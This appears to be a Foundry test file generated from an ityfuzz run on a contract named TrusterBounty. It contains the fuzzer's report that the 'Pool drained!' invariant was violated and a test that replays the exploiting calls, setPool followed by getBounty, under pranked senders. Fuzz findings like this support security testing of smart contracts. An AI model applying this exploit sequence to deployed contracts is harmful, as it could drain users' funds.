// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

// ityfuzz evm -t 'out/TrusterBounty*' -f
/*

😊😊 Found violations!


================ Description ================
[Bug]: Invariant "Pool drained!" violated
[Bug]: Invariant "Bug" violated
================ Trace ================
[Sender] 0x35c9dfd76bf02107ff4f7128Bd69716612d31dDb
   ├─[1] 0x887dB5715868498Cff494b5Dcc8eDA6CE5B7652a.setPool(0x887dB5715868498Cff494b5Dcc8eDA6CE5B7652a, 0xe1A425f1AC34A8a441566f93c82dD730639c8510)
   │  │  └─[3] 0x887dB5715868498Cff494b5Dcc8eDA6CE5B7652a.call{value: 1730.2871 ether}(abi.encodeWithSelector(0x00000000, ru))
[Sender] 0x68Dd4F5AC792eAaa5e36f4f4e0474E0625dc9024
   ├─[1] 0x887dB5715868498Cff494b5Dcc8eDA6CE5B7652a.getBounty()
   │  │  └─[3] 0x887dB5715868498Cff494b5Dcc8eDA6CE5B7652a.call(abi.encodeWithSelector(0x00000000, xe1A425f1AC34A8a441566f93c82dD730639c851))


 */

contract Out is Test {
    function setUp() public {
    }

    function test() public {
        vm.prank(0x35c9dfd76bf02107ff4f7128Bd69716612d31dDb);
        I(0x887dB5715868498Cff494b5Dcc8eDA6CE5B7652a).setPool(0x887dB5715868498Cff494b5Dcc8eDA6CE5B7652a, 0xe1A425f1AC34A8a441566f93c82dD730639c8510);
        vm.prank(0x68Dd4F5AC792eAaa5e36f4f4e0474E0625dc9024);
        I(0x887dB5715868498Cff494b5Dcc8eDA6CE5B7652a).getBounty();
    }

    // Stepping with return
    receive() external payable {}
}

interface I {
    function setPool(address,address) external payable;
    function getBounty() external payable;
}
